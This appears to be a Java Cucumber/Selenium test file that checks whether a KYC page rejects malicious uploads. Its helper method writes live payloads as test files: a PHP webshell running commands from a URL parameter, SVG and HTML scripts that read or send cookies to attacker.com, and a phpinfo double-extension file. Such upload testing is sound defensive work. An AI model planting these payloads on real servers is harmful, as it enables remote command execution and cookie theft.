package stepdefs;

import config.Config;
import context.DriverContext;
import io.cucumber.java.en.*;
import org.openqa.selenium.By;
import org.openqa.selenium.WebElement;
import org.openqa.selenium.support.ui.ExpectedConditions;
import org.testng.Assert;

import java.io.File;
import java.io.FileWriter;
import java.io.IOException;
import java.nio.file.Files;

public class TC006_MaliciousFileUploadSteps {

    @When("I navigate to the Porter KYC page")
    public void navigateToKYCPage() {
        DriverContext.getDriver().get(Config.PORTER_KYC_URL);
        DriverContext.getWait().until(ExpectedConditions.urlContains("kyc"));
    }

    @When("I attempt to upload a file named {string} with content {string}")
    public void uploadMaliciousFile(String filename, String description) throws IOException {
        File tempFile = buildMaliciousFile(filename);
        WebElement input = findFileInput();
        if (input == null) throw new io.cucumber.java.PendingException("No file input found on KYC page.");
        input.sendKeys(tempFile.getAbsolutePath());
        clickUploadSubmit();
        try { Thread.sleep(2000); } catch (InterruptedException ignored) {}
        tempFile.delete();
    }

    @Then("the upload should be rejected with an appropriate error")
    public void verifyUploadRejected() {
        String src = DriverContext.getDriver().getPageSource().toLowerCase();
        boolean rejected = src.contains("invalid file") || src.contains("only images") ||
                           src.contains("unsupported") || src.contains("not allowed") ||
                           src.contains("error") || src.contains("file type");
        boolean accepted = src.contains("uploaded successfully") || src.contains("submitted");
        Assert.assertFalse(accepted && !rejected,
            "VULNERABILITY: Server accepted a malicious/invalid file upload.");
    }

    @Then("no success confirmation should be displayed")
    public void verifyNoSuccessConfirmation() {
        String src = DriverContext.getDriver().getPageSource().toLowerCase();
        Assert.assertFalse(src.contains("uploaded successfully") || src.contains("upload success"),
            "VULNERABILITY: Success message was shown after malicious file upload.");
    }

    @When("I attempt to upload a PHP webshell file to the KYC section")
    public void uploadPHPWebshell() throws IOException {
        File phpFile = buildMaliciousFile("shell.php");
        WebElement input = findFileInput();
        if (input == null) throw new io.cucumber.java.PendingException("No file input found.");
        input.sendKeys(phpFile.getAbsolutePath());
        clickUploadSubmit();
        try { Thread.sleep(3000); } catch (InterruptedException ignored) {}
        phpFile.delete();
    }

    @Then("the server must not execute the uploaded file")
    public void verifyFileNotExecuted() {
        String src = DriverContext.getDriver().getPageSource();
        Assert.assertFalse(src.contains("PWNED"),
            "CRITICAL VULNERABILITY: PHP webshell was executed by the server! RCE is possible.");
    }

    @Then("the response must not contain the string {string}")
    public void verifyResponseDoesNotContain(String forbidden) {
        Assert.assertFalse(DriverContext.getDriver().getPageSource().contains(forbidden),
            "VULNERABILITY: Response contains forbidden string: " + forbidden);
    }

    @When("I attempt to upload an empty file to the KYC section")
    public void uploadEmptyFile() throws IOException {
        File emptyFile = Files.createTempFile("empty_", ".jpg").toFile();
        WebElement input = findFileInput();
        if (input == null) throw new io.cucumber.java.PendingException("No file input found.");
        input.sendKeys(emptyFile.getAbsolutePath());
        clickUploadSubmit();
        try { Thread.sleep(2000); } catch (InterruptedException ignored) {}
        emptyFile.delete();
    }

    // ── Helpers ─────────────────────────────────────────────────────────────

    private WebElement findFileInput() {
        try {
            return DriverContext.getWait().until(
                ExpectedConditions.presenceOfElementLocated(By.cssSelector("input[type='file']")));
        } catch (Exception e) { return null; }
    }

    private void clickUploadSubmit() {
        try {
            DriverContext.getDriver()
                .findElement(By.cssSelector("button[type='submit'], button[class*='upload' i]"))
                .click();
        } catch (Exception ignored) {}
    }

    private File buildMaliciousFile(String filename) throws IOException {
        String ext = filename.substring(filename.lastIndexOf('.') + 1);
        File f = Files.createTempFile(filename.replace(".", "_"), "." + ext).toFile();
        try (FileWriter fw = new FileWriter(f)) {
            switch (filename) {
                case "shell.php"      -> fw.write("<?php system($_GET['cmd']); echo 'PWNED'; ?>");
                case "xss.svg"        -> fw.write("<svg xmlns='http://www.w3.org/2000/svg'><script>alert(document.cookie)</script></svg>");
                case "evil.html"      -> fw.write("<html><script>fetch('https://attacker.com?c='+document.cookie)</script></html>");
                case "double.php.jpg" -> fw.write("<?php phpinfo(); ?>");
                case "huge.jpg"       -> fw.write("A".repeat(10 * 1024 * 1024));
                default               -> fw.write("malicious content");
            }
        }
        return f;
    }
}
